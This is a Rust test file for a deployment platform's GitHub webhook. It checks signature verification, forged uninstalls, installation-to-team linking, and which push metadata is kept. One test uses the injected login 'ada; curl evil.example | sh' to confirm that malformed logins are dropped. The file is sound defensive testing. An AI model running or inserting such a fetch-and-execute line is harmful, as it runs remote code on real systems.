//! GitHub's webhook, attacked and used: only a delivery signed with the secret deploys anything.

use axum::body::Body;
use axum::http::{Request, StatusCode};
use http_body_util::BodyExt;
use serde_json::{Value, json};
use tower::ServiceExt;
use weft_adapter_fakes::{
    ManualClock, MemoryAccounts, MemoryActivity, MemoryBypass, MemoryDeployments, MemoryDomains, MemoryEnv,
    MemoryJobs, MemoryLogs, MemoryProjects, MemoryServers, SequentialIds, TestMessageAuth, TestSealer,
};
use weft_application::NewProject;
use weft_ports::MessageAuth;
use weft_reach::Trust;

use crate::config::Config;
use crate::http::router;
use crate::state::{AppState, InMemory};

#[path = "github_deleted_tests.rs"]
mod deleted;

const SECRET: &str = "the webhook secret";

async fn state() -> AppState<InMemory> {
    let config = Config {
        listen: "127.0.0.1:0".parse().unwrap(),
        platform_domain: "weft.test".to_owned(),
        previews_domain: "preview.test".to_owned(),
        token: "t".repeat(32),
        agent_token: None,
        database_url: None,
        secret_key: None,
        github_webhook_secret: Some(SECRET.to_owned()),
        public_url: "http://cp.weft.test".to_owned(),
        mcp_url: None,
        github_app: None,
        weft_app: None,
        releases_url: "https://releases.weft.test".to_owned(),
        release_version: "0.1.0".to_owned(),
        freeze_previews_after: Some(900),
        posthog: None,
        environment: "production",
        github_token: None,
        dashboard_dir: None,
        cloud_apis: crate::config::CloudApis::default(),
        vercel_api: None,
        open_sign_up: false,
        private_buckets: false,
        private_ssh: false,
        stripe: None,
        web_risk: None,
        preview_wildcard: true,
        demo: false,
        reviewer: None,
        abuse: Default::default(),
        github_urls: crate::config::GitHubUrls::github_com(),
    };
    let (projects, env, activity): (MemoryProjects, MemoryEnv, MemoryActivity) = Default::default();
    let servers = MemoryServers::beside(&activity);
    let marketplace = weft_adapter_fakes::MemoryMarketplace::beside(&projects, &env, &activity, &servers);
    let stores = (
        projects,
        MemoryDeployments::default(),
        MemoryJobs::default(),
        servers,
        env,
        MemoryLogs::default(),
        MemoryDomains::default(),
        MemoryBypass::default(),
        MemoryAccounts::default(),
        weft_adapter_fakes::MemoryClouds::default(),
        activity,
        weft_adapter_fakes::MemoryIdempotency::default(),
        weft_adapter_fakes::MemoryStorage::default(),
        weft_adapter_fakes::MemoryMetrics::default(),
        weft_adapter_fakes::MemoryUptime::default(),
        weft_adapter_fakes::MemoryBackgroundJobs::default(),
        weft_adapter_fakes::MemoryRollouts::default(),
        weft_adapter_fakes::MemoryDiskWrites::default(),
        weft_adapter_fakes::MemoryBilling::default(),
        weft_adapter_fakes::MemoryAllowances::default(),
        weft_adapter_fakes::MemoryAbuse::default(),
        weft_adapter_fakes::MemoryUploads::default(),
        weft_adapter_fakes::MemoryAppStates::default(),
        weft_adapter_fakes::MemoryNetworks::default(),
        marketplace,
        weft_adapter_fakes::MemoryShareLinks::default(),
        weft_adapter_fakes::MemoryAppKeys::default(),
        weft_adapter_fakes::MemoryReferrals::default(),
        weft_adapter_fakes::MemoryHygiene::default(),
        weft_adapter_fakes::MemoryWebhooks::default(),
    );
    let (ids, clock) = (SequentialIds::default(), ManualClock::at(1));
    let state = AppState::new(stores, ids, clock, TestSealer::default(), &config, &Trust::default())
        .with_github_webhook(TestMessageAuth::new(SECRET));
    state.projects().create(&weft_domain::TeamId::first(), &shop()).await.unwrap();
    state
}

fn shop() -> NewProject {
    NewProject {
        name: "shop".to_owned(),
        repo: "acme/shop".to_owned(),
        root_directory: None,
        production_branch: None,
        dockerfile_path: None,
        node_version: None,
    }
}

/// A commit as GitHub sends it: its full id.
const COMMIT: &str = "1a2b3c0000000000000000000000000000000000";

fn push(reference: &str, after: &str) -> String {
    json!({ "ref": reference, "after": after, "deleted": false, "repository": { "full_name": "acme/shop" } })
        .to_string()
}

fn signature(secret: &str, body: &str) -> String {
    let tag = TestMessageAuth::new(secret).sign(body.as_bytes());
    format!("sha256={}", tag.iter().map(|b| format!("{b:02x}")).collect::<String>())
}

async fn deliver(
    state: &AppState<InMemory>,
    event: &str,
    body: &str,
    signature: Option<&str>,
) -> (StatusCode, Value) {
    let mut request = Request::post("/v1/webhooks/github").header("x-github-event", event);
    if let Some(signature) = signature {
        request = request.header("x-hub-signature-256", signature);
    }
    let response =
        router(state.clone()).oneshot(request.body(Body::from(body.to_owned())).unwrap()).await.unwrap();
    let status = response.status();
    let bytes = response.into_body().collect().await.unwrap().to_bytes();
    (status, serde_json::from_slice(&bytes).unwrap_or(Value::Null))
}

async fn deployments(state: &AppState<InMemory>) -> usize {
    let project = state.projects().get(&weft_domain::TeamId::first(), "shop").await.unwrap();
    state.deployments().list(&project.id).await.unwrap().revisions.len()
}

#[tokio::test]
async fn deploys_the_pushed_branch_at_its_commit() {
    let state = state().await;
    let body = push("refs/heads/feature/login", COMMIT);
    let (status, answer) = deliver(&state, "push", &body, Some(&signature(SECRET, &body))).await;
    assert_eq!(status, StatusCode::ACCEPTED);
    assert_eq!(answer["deployments"][0]["project"], "shop");
    let project = state.projects().get(&weft_domain::TeamId::first(), "shop").await.unwrap();
    let revision = state.deployments().list(&project.id).await.unwrap().revisions.remove(0);
    assert_eq!((revision.branch.as_str(), revision.commit.as_deref()), ("feature/login", Some(COMMIT)));
}

#[tokio::test]
async fn skips_a_preview_push_when_branch_previews_are_off_and_still_deploys_production() {
    let state = state().await;
    let team = weft_domain::TeamId::first();
    state.projects().set_branch_previews_enabled(&team, "shop", false).await.unwrap();

    let preview = push("refs/heads/feature/login", COMMIT);
    let (status, answer) = deliver(&state, "push", &preview, Some(&signature(SECRET, &preview))).await;
    assert_eq!(status, StatusCode::ACCEPTED);
    assert_eq!(answer["deployments"], json!([]));
    assert_eq!(answer["skipped"], json!([{ "project": "shop", "reason": "branch previews are disabled" }]));
    assert_eq!(deployments(&state).await, 0);

    let production = push("refs/heads/main", "2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e");
    let (status, answer) = deliver(&state, "push", &production, Some(&signature(SECRET, &production))).await;
    assert_eq!(status, StatusCode::ACCEPTED);
    assert_eq!(answer["deployments"][0]["project"], "shop");
    assert!(answer.get("skipped").is_none());
    assert_eq!(deployments(&state).await, 1);
}

#[tokio::test]
async fn skips_every_push_when_auto_deploy_is_off() {
    let state = state().await;
    let team = weft_domain::TeamId::first();
    state.projects().set_auto_deploy(&team, "shop", false).await.unwrap();

    let production = push("refs/heads/main", COMMIT);
    let (status, answer) = deliver(&state, "push", &production, Some(&signature(SECRET, &production))).await;
    assert_eq!(status, StatusCode::ACCEPTED);
    assert_eq!(answer["deployments"], json!([]));
    assert_eq!(answer["skipped"], json!([{ "project": "shop", "reason": "auto-deploy is off" }]));
    assert_eq!(deployments(&state).await, 0);

    let preview = push("refs/heads/feature/login", "2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e");
    let (status, answer) = deliver(&state, "push", &preview, Some(&signature(SECRET, &preview))).await;
    assert_eq!(status, StatusCode::ACCEPTED);
    assert_eq!(answer["skipped"], json!([{ "project": "shop", "reason": "auto-deploy is off" }]));
    assert_eq!(deployments(&state).await, 0);
}

/// GitHub is answered as for any push that builds nothing: refused, it would read as Weft being broken.
#[tokio::test]
async fn skips_a_push_to_a_project_with_all_it_may_have_waiting() {
    let state = state().await;
    let project = state.projects().get(&weft_domain::TeamId::first(), "shop").await.unwrap();
    for _ in 0..weft_domain::MOST_WAITING_JOBS {
        state.builds().deploy(&project, "main", None).await.unwrap();
    }
    let body = push("refs/heads/main", COMMIT);
    let (status, answer) = deliver(&state, "push", &body, Some(&signature(SECRET, &body))).await;
    assert_eq!(status, StatusCode::ACCEPTED);
    assert_eq!(
        (answer["deployments"].clone(), &answer["skipped"][0]["project"]),
        (json!([]), &json!("shop"))
    );
    assert_eq!(deployments(&state).await, weft_domain::MOST_WAITING_JOBS);
}

#[tokio::test]
async fn refuses_an_unsigned_a_forged_or_a_tampered_delivery() {
    let state = state().await;
    let body = push("refs/heads/main", COMMIT);
    let tampered = push("refs/heads/main", "e7110000000000000000000000000000000000ff");
    for (body, signature) in [
        (body.clone(), None),
        (body.clone(), Some(signature("another secret", &body))),
        (body.clone(), Some("sha256=zz".to_owned())),
        (body.clone(), Some(signature(SECRET, &body).replace("sha256=", "sha1="))),
        // A signature GitHub really made, over a body someone changed.
        (tampered, Some(signature(SECRET, &body))),
    ] {
        let (status, answer) = deliver(&state, "push", &body, signature.as_deref()).await;
        assert_eq!(
            (status, answer["code"].as_str()),
            (StatusCode::UNAUTHORIZED, Some("unauthorized")),
            "{signature:?}"
        );
    }
    assert_eq!(deployments(&state).await, 0);
}

#[tokio::test]
async fn answers_pings_and_ignores_other_events() {
    let state = state().await;
    let (status, answer) = deliver(&state, "ping", "{}", Some(&signature(SECRET, "{}"))).await;
    assert_eq!((status, answer["pong"].as_bool()), (StatusCode::OK, Some(true)));
    let (status, _) = deliver(&state, "issues", "{}", Some(&signature(SECRET, "{}"))).await;
    assert_eq!(status, StatusCode::ACCEPTED);
    assert_eq!(deployments(&state).await, 0);
}

#[tokio::test]
async fn is_off_without_a_secret() {
    let mut state = state().await;
    state.github_webhook = None;
    let body = push("refs/heads/main", COMMIT);
    let (status, answer) = deliver(&state, "push", &body, Some(&signature(SECRET, &body))).await;
    assert_eq!((status, answer["code"].as_str()), (StatusCode::NOT_FOUND, Some("not_found")));
}

/// The state with Weft's GitHub App installed on acme as installation 7, linked to `linked_to` if any.
async fn with_the_app(linked_to: Option<&str>) -> AppState<InMemory> {
    use weft_ports::InstallationStore;
    let app = weft_adapter_fakes::FakeGitHubApp::default();
    app.install(7, "acme", weft_domain::AccountKind::Organization, &[("acme/shop", true)]);
    let installations = weft_adapter_fakes::MemoryInstallations::default();
    if let Some(team) = linked_to {
        let team = weft_domain::TeamId::parse(team).unwrap();
        let installation = weft_domain::Installation {
            id: 7,
            account: "acme".to_owned(),
            kind: weft_domain::AccountKind::Organization,
            team,
        };
        installations.link(&installation).await.unwrap();
    }
    state().await.with_github_app(app, installations)
}

fn push_from(installation: u64) -> String {
    let mut push: Value = serde_json::from_str(&push("refs/heads/main", COMMIT)).unwrap();
    push["installation"] = json!({ "id": installation });
    push.to_string()
}

#[tokio::test]
async fn a_push_from_an_installation_no_team_linked_deploys_nothing() {
    let state = with_the_app(None).await;
    let body = push_from(7);
    let (status, answer) = deliver(&state, "push", &body, Some(&signature(SECRET, &body))).await;
    assert_eq!((status, answer["deployments"].clone()), (StatusCode::ACCEPTED, json!([])));
    assert_eq!(deployments(&state).await, 0);
}

#[tokio::test]
async fn a_push_from_another_teams_installation_deploys_nothing_of_this_team() {
    let state = with_the_app(Some("team_gh_monalisa")).await;
    let body = push_from(7);
    deliver(&state, "push", &body, Some(&signature(SECRET, &body))).await;
    assert_eq!(
        deployments(&state).await,
        0,
        "shop is the first team's, and installation 7 is monalisa's team's"
    );
    let ours = with_the_app(Some(weft_domain::TeamId::first().as_str())).await;
    deliver(&ours, "push", &body, Some(&signature(SECRET, &body))).await;
    assert_eq!(deployments(&ours).await, 1);
}

#[tokio::test]
async fn a_forged_uninstall_unlinks_nothing() {
    let state = with_the_app(Some(weft_domain::TeamId::first().as_str())).await;
    let body = json!({ "action": "deleted", "installation": { "id": 7 } }).to_string();
    let (status, _) = deliver(&state, "installation", &body, Some(&signature("another secret", &body))).await;
    assert_eq!(status, StatusCode::UNAUTHORIZED);
    let push = push_from(7);
    deliver(&state, "push", &push, Some(&signature(SECRET, &push))).await;
    assert_eq!(deployments(&state).await, 1, "the installation is still the team's");
    let (status, answer) = deliver(&state, "installation", &body, Some(&signature(SECRET, &body))).await;
    assert_eq!((status, answer["unlinked"].as_bool()), (StatusCode::ACCEPTED, Some(true)));
}

#[tokio::test]
async fn the_setup_url_links_nothing_until_github_says_who_is_signing_in() {
    let state = with_the_app(None).await;
    let request = Request::get("/v1/github/installed?installation_id=7&setup_action=install");
    let response = router(state.clone()).oneshot(request.body(Body::empty()).unwrap()).await.unwrap();
    assert_eq!(response.status(), StatusCode::SEE_OTHER);
    let to = response.headers()["location"].to_str().unwrap().to_owned();
    assert_eq!(to, "/v1/auth/github?next=/&installation=7");
    let body = push_from(7);
    deliver(&state, "push", &body, Some(&signature(SECRET, &body))).await;
    assert_eq!(deployments(&state).await, 0, "typing an installation's id into the address linked it");
}

/// A push as GitHub sends one, with what it says of the repository and the commit's author (decision 0142).
fn push_by(branch: &str, login: &str) -> String {
    push_with(branch, login, None)
}

fn push_with(branch: &str, login: &str, message: Option<&str>) -> String {
    let mut head = json!({ "id": COMMIT, "author": { "name": "Ada Lovelace", "username": login } });
    if let Some(message) = message {
        head["message"] = json!(message);
    }
    json!({
        "ref": format!("refs/heads/{branch}"),
        "after": COMMIT,
        "repository": { "full_name": "acme/shop", "id": 117_716_146 },
        "head_commit": head,
    })
    .to_string()
}

async fn github_of_newest(state: &AppState<InMemory>) -> Option<weft_domain::GitHubIds> {
    let project = state.projects().get(&weft_domain::TeamId::first(), "shop").await.unwrap();
    state.deployments().list(&project.id).await.unwrap().revisions.remove(0).github
}

#[tokio::test]
async fn a_push_keeps_the_repositorys_id_its_authors_login_and_the_pull_request_open_from_its_branch() {
    let pulls = weft_adapter_fakes::FakePullRequests::default();
    let repo = weft_domain::RepoRef::parse("acme/shop").unwrap();
    pulls.open(&repo, 7, "feature/login");
    pulls.open(&repo, 9, "feature/other");
    let state = state().await.with_pull_requests(pulls);
    let body = push_by("feature/login", "Ada-L");
    assert_eq!(deliver(&state, "push", &body, Some(&signature(SECRET, &body))).await.0, StatusCode::ACCEPTED);
    let said = weft_domain::GitHubIds::new(Some(117_716_146), Some("Ada-L"), Some(7));
    assert_eq!(github_of_newest(&state).await, Some(said));
    let body = push_by("main", "Ada-L");
    deliver(&state, "push", &body, Some(&signature(SECRET, &body))).await;
    let none_open = weft_domain::GitHubIds::new(Some(117_716_146), Some("Ada-L"), None);
    assert_eq!(github_of_newest(&state).await, Some(none_open), "no pull request is open from main");
}

#[tokio::test]
async fn a_login_not_in_githubs_shape_is_not_kept_and_with_no_code_host_no_pull_request_is_known() {
    let state = state().await;
    let body = push_by("main", "ada; curl evil.example | sh");
    assert_eq!(deliver(&state, "push", &body, Some(&signature(SECRET, &body))).await.0, StatusCode::ACCEPTED);
    let repo_only = weft_domain::GitHubIds::new(Some(117_716_146), None, None);
    assert_eq!(github_of_newest(&state).await, Some(repo_only));
}

#[tokio::test]
async fn a_push_keeps_the_head_commits_message_on_the_revision() {
    let state = state().await;
    let body = push_with("main", "Ada-L", Some("Fix the cart\n\nIt dropped the last item."));
    assert_eq!(deliver(&state, "push", &body, Some(&signature(SECRET, &body))).await.0, StatusCode::ACCEPTED);
    let project = state.projects().get(&weft_domain::TeamId::first(), "shop").await.unwrap();
    let revision = state.deployments().list(&project.id).await.unwrap().revisions.remove(0);
    assert_eq!(revision.commit_message.as_deref(), Some("Fix the cart\n\nIt dropped the last item."));
    let listed = state.deployments().list(&project.id).await.unwrap();
    let domains =
        weft_contracts::Domains { platform: "weft.test".into(), previews: "preview.weft.test".into() };
    let view = weft_contracts::DeploymentView::of(&project, &listed.revisions[0], false, &domains);
    assert_eq!(view.commit_title.as_deref(), Some("Fix the cart"));
    assert_eq!(view.commit_body.as_deref(), Some("It dropped the last item."));
}
